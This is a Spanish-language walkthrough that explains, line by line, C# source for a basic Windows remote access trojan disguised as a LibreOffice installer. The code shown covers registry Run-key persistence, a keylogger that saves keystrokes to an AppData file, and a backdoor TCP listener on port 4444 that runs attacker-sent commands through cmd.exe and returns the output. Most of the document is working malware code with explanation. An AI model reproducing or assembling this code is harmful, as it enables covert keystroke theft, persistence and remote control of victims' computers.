1. Las Librerías (using)

Estas líneas no hacen nada al ejecutar, solo le dicen al compilador qué herramientas tiene disponibles.

using System;: Carga las clases base de .NET. Sin esto, no podrías usar Console, Thread ni Exception.
using System.IO;: Habilita la lectura y escritura de archivos (File, Path).
using System.Diagnostics;: Permite interactuar con procesos del sistema (como abrir CMD).
using System.Runtime.InteropServices;: Permite llamar a funciones escritas en C++ nativo de Windows (DLLs).
using System.Net; y System.Net.Sockets;: Necesarias para crear servidores y clientes TCP/IP.
using System.Text;: Para convertir texto a bytes y viceversa.
using System.Threading;: Para crear hilos de ejecución paralelos.
using Microsoft.Win32;: Acceso directo al Registro de Windows.


2. Variables Globales (Memoria RAM)

Estas variables se guardan en la memoria mientras el programa corre.

private static string AppPath = Application.ExecutablePath;
Application.ExecutablePath: Obtiene la ruta completa del archivo .exe que se está ejecutando (ej: C:\Users\Victima\AppData\Local\Temp\fake_update.exe).
string: Guarda esa ruta como texto.
private static string LogFile = Path.Combine(...)
Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData): Busca la carpeta oculta %AppData% del usuario actual (ej: C:\Users\Victima\AppData\Roaming).
Path.Combine(..., "log_viewer.dat"): Une esa ruta con el nombre del archivo. Resultado: C:\Users\Victima\AppData\Roaming\log_viewer.dat. Aquí se guardarán las teclas pulsadas.
private static string CredsFile = ...
Igual que arriba, pero guarda las credenciales robadas en admin_creds.txt.
private static Thread serverThread;
Reserva un espacio en memoria para guardar el objeto "Hilo" que ejecutará el servidor.


3. La Llamada a Windows (DllImport)


        [DllImport("user32.dll")]
        static extern short GetAsyncKeyState(int vKey);


[DllImport("user32.dll")]: Dice al compilador: "Esta función no está en  , está en la librería de Windows llamada user32.dll".
static extern: Indica que la función es externa (externa al código  ).
short: El tipo de dato que devuelve la función (un número corto).
GetAsyncKeyState(int vKey): Es el nombre de la función nativa.
int vKey: Recibe un número (el código de la tecla).
Qué hace realmente: Consulta al sistema operativo si esa tecla específica fue presionada desde la última vez que se consultó. Si devuelve -32767, significa que la tecla fue presionada.


4. Constantes de Teclas (Los códigos)

Estos son los códigos numéricos que Windows usa para identificar cada tecla.

const int VK_BACK = 0x08;: Código hexadecimal para la tecla Backspace.
const int VK_TAB = 0x09;: Código para Tabulador.
const int VK_RETURN = 0x0D;: Código para Enter.
const int VK_SHIFT = 0x10;: Código para la tecla Shift.
const int VK_CONTROL = 0x11;: Código para Ctrl.
const int VK_MENU = 0x12;: Código para Alt.
const int VK_CAPITAL = 0x14;: Código para Bloq Mayús (Caps Lock).
const int VK_ESCAPE = 0x1B;: Código para Esc.
const int VK_SPACE = 0x20;: Código para Barra Espaciadora.

(Nota: VK_PRIOR y VK_NEXT tienen el mismo valor 0x21 en este código, lo cual es un error menor, pero funciona porque solo se usan para detectar presión).

5. Método Main (El Inicio)
A. Simulación Visual


Console.WriteLine("Instalando LibreOffice... Por favor espere.");
Escribe texto en la pantalla negra (consola).
 
 
 
        for (int i = 0; i <= 100; i += 5) {
            Console.SetCursorPosition(0, 1);
            Console.Write($"Progreso: {i}%");
            Thread.Sleep(50);
        }


for (...): Un bucle que va de 0 a 100 en pasos de 5.
Console.SetCursorPosition(0, 1): Mueve el cursor de texto a la columna 0, fila 1. Esto permite "borrar" visualmente la línea anterior sin borrarla realmente, creando el efecto de barra de progreso.
Console.Write(...): Escribe el porcentaje actual.
Thread.Sleep(50): Pausa la ejecución 50 milisegundos. Esto hace que la animación sea visible para el ojo humano.
B. Persistencia en el Registro
 
        try {
            Microsoft.Win32.Registry.CurrentUser.OpenSubKey("Software\\Microsoft\\Windows\\CurrentVersion\\Run", true)
                .SetValue("LogViewerUpdate", Application.ExecutablePath);
        } catch { }


Microsoft.Win32.Registry: Accede al editor de registro de Windows.
CurrentUser: Se refiere al registro del usuario que inició sesión (no de todo el PC).
OpenSubKey("...\\Run", true): Abre la clave donde Windows guarda los programas de inicio. El true significa "modo de escritura".
SetValue("LogViewerUpdate", Application.ExecutablePath): Crea una nueva entrada llamada "LogViewerUpdate" cuyo valor es la ruta del virus. Así, Windows lo lanza automáticamente al encender.
try { ... } catch { }: Si falla (por ejemplo, si el usuario no tiene permisos), ignora el error y sigue.
C. Iniciar el Servidor Backdoor
 
 
 
serverThread = new Thread(RunServer);
serverThread.IsBackground = true;
serverThread.Start();
new Thread(RunServer): Crea un nuevo hilo de ejecución que correrá la función RunServer.
IsBackground = true: Hace que si el programa principal muera, este hilo también muera (para no dejar procesos colgantes).
Start(): Comienza a ejecutar RunServer en paralelo con el resto del código.
D. Iniciar el Keylogger
 
 
 
MonitorKeys();
Llama a la función que empieza a escuchar el teclado. Como está en el hilo principal, bloquea la consola hasta que termine (pero como es un while(true), nunca termina).
6. El Keylogger (MonitorKeys y ProcessKey)
Bucle de Escucha
 
 
 
static void MonitorKeys() {
    while (true) {
        for (int i = 0; i < 256; i++) {
            if (GetAsyncKeyState(i) == -32767) {
                ProcessKey(i);
            }
        }
        Thread.Sleep(10);
    }
}
while (true): Bucle infinito. El keylogger nunca para.
for (int i = 0; i < 256; i++): Revisa todos los códigos de tecla posibles (0-255).
GetAsyncKeyState(i) == -32767:
-32767 en binario es 1000 0000 0000 0001.
El bit más alto (signo) indica si la tecla fue presionada desde la última consulta.
Si es verdadero, llama a ProcessKey(i) con el código de esa tecla.
Thread.Sleep(10): Espera 10ms para no consumir toda la CPU.
Procesamiento de Teclas
 
 
 
static void ProcessKey(int key) {
    string text = "";
    
    if (key == VK_RETURN) text = "[ENTER]\n";
    else if (key == VK_BACK) text = "[BACKSPACE]";
    // ... otros casos ...
Convierte el código numérico en texto legible.
[ENTER]\n: Añade un salto de línea real después de Enter.
[BACKSPACE]: Solo escribe el texto, no borra el carácter anterior en el log (el keylogger no "borra" en el archivo, solo registra lo que se presionó).
Manejo de Letras (A-Z)
 
 
 
else if (key >= 65 && key <= 90) { // A-Z
    bool shift = (GetAsyncKeyState(VK_SHIFT) & 0x8000) != 0;
    bool caps = (GetAsyncKeyState(VK_CAPITAL) & 0x0001) != 0;
    
    char c = (char)key;
    if ((shift && !caps) || (!shift && caps)) c = char.ToUpper(c);
    else if (shift && caps) c = char.ToLower(c);
    else c = char.ToLower(c); 
    
    text = c.ToString();
}
key >= 65 && key <= 90: Detecta letras mayúsculas en ASCII (A=65, Z=90).
GetAsyncKeyState(VK_SHIFT) & 0x8000: Comprueba si Shift está presionado.
GetAsyncKeyState(VK_CAPITAL) & 0x0001: Comprueba si Caps Lock está activo.
Lógica de Mayúsculas/Minúsculas:
Si Shift está ON y Caps OFF -> Mayúscula.
Si Shift está ON y Caps ON -> Minúscula (porque Caps invierte Shift).
Si Shift está OFF y Caps ON -> Minúscula.
Si Shift está OFF y Caps OFF -> Minúscula.
text = c.ToString(): Guarda la letra procesada.
Manejo de Números (0-9)
 
 
 
else if (key >= 48 && key <= 57) { // 0-9
    bool shift = (GetAsyncKeyState(VK_SHIFT) & 0x8000) != 0;
    text = shift ? GetShiftedNumber(key) : ((char)(key)).ToString();
}
key >= 48 && key <= 57: Detecta números.
shift ? GetShiftedNumber(key) : ...:
Si Shift está presionado, llama a GetShiftedNumber para obtener el símbolo superior (ej: 1 -> !).
Si no, guarda el número normal.
Guardar en Archivo
 
 
 
File.AppendAllText(logFile, text);
File.AppendAllText: Abre el archivo log_viewer.dat, añade el texto al final y lo cierra. Si el archivo no existe, lo crea.
7. Servidor Backdoor (RunServer)
 
 
 
static void RunServer() {
    TcpListener server = new TcpListener(IPAddress.Any, 4444);
    server.Start();
    Console.WriteLine("[DEBUG] Backdoor activo en puerto 4444");
TcpListener: Crea un objeto que escucha conexiones de red.
IPAddress.Any: Escucha en todas las tarjetas de red (Wi-Fi, Ethernet).
4444: El puerto donde se conectará el atacante.
server.Start(): Comienza a escuchar.
 
 
 
while (true) {
    TcpClient client = server.AcceptTcpClient();
    NetworkStream stream = client.GetStream();
    byte[] buffer = new byte[1024];
    int bytesRead = stream.Read(buffer, 0, buffer.Length);
    string command = Encoding.ASCII.GetString(buffer, 0, bytesRead);
AcceptTcpClient(): Se detiene hasta que alguien conecta.
GetStream(): Obtiene el flujo de datos de esa conexión.
byte[] buffer = new byte[1024]: Crea un contenedor de 1KB para recibir datos.
stream.Read(...): Lee los datos entrantes en el buffer.
Encoding.ASCII.GetString(...): Convierte esos bytes en texto (el comando que envió el atacante).
 
 
 
string output = ExecuteCommand(command.Trim());
byte[] response = Encoding.ASCII.GetBytes(output);
stream.Write(response, 0, response.Length);
stream.Flush();
client.Close();
ExecuteCommand: Ejecuta el comando recibido (ver abajo).
Encoding.ASCII.GetBytes: Convierte la respuesta (texto) a bytes para enviarla.
stream.Write: Envía los bytes de vuelta al atacante.
stream.Flush(): Asegura que todos los datos se envíen inmediatamente.
client.Close(): Cierra la conexión con ese cliente específico.
8. Ejecución de Comandos (ExecuteCommand)
 
 
 
static string ExecuteCommand(string cmd) {
    try {
        ProcessStartInfo psi = new ProcessStartInfo("cmd.exe", "/C " + cmd);
        psi.RedirectStandardOutput = true;
        psi.UseShellExecute = false;
        Process p = Process.Start(psi);
        string outStr = p.StandardOutput.ReadToEnd();
        p.WaitForExit();
        return outStr;
    } catch (Exception e) {
        return "Error: " + e.Message;
    }
}
ProcessStartInfo: Objeto que configura cómo iniciar un proceso.
"cmd.exe": El intérprete de comandos de Windows.
"/C " + cmd: El switch /C dice a CMD: "Ejecuta este comando y luego ciérrate".
psi.RedirectStandardOutput = true: Captura lo que CMD imprimiría en pantalla y lo guarda en una variable de salida.
psi.UseShellExecute = false: Necesario para poder redirigir la salida.
Process.Start(psi): Lanza el proceso.
p.StandardOutput.ReadToEnd(): Lee toda la salida del comando hasta que termina.
p.WaitForExit(): Espera a que el comando termine antes de devolver la salida.
return outStr: Devuelve el resultado al servidor para enviárselo al atacante.
Resumen Final

Este código es un Troyano de Acceso Remoto (RAT) básico.

Se esconde en el registro y carpeta Startup.
Espía todo lo que escribes (keylogger).
Permite control remoto vía puerto 4444.
Engaña al usuario con una falsa instalación de LibreOffice.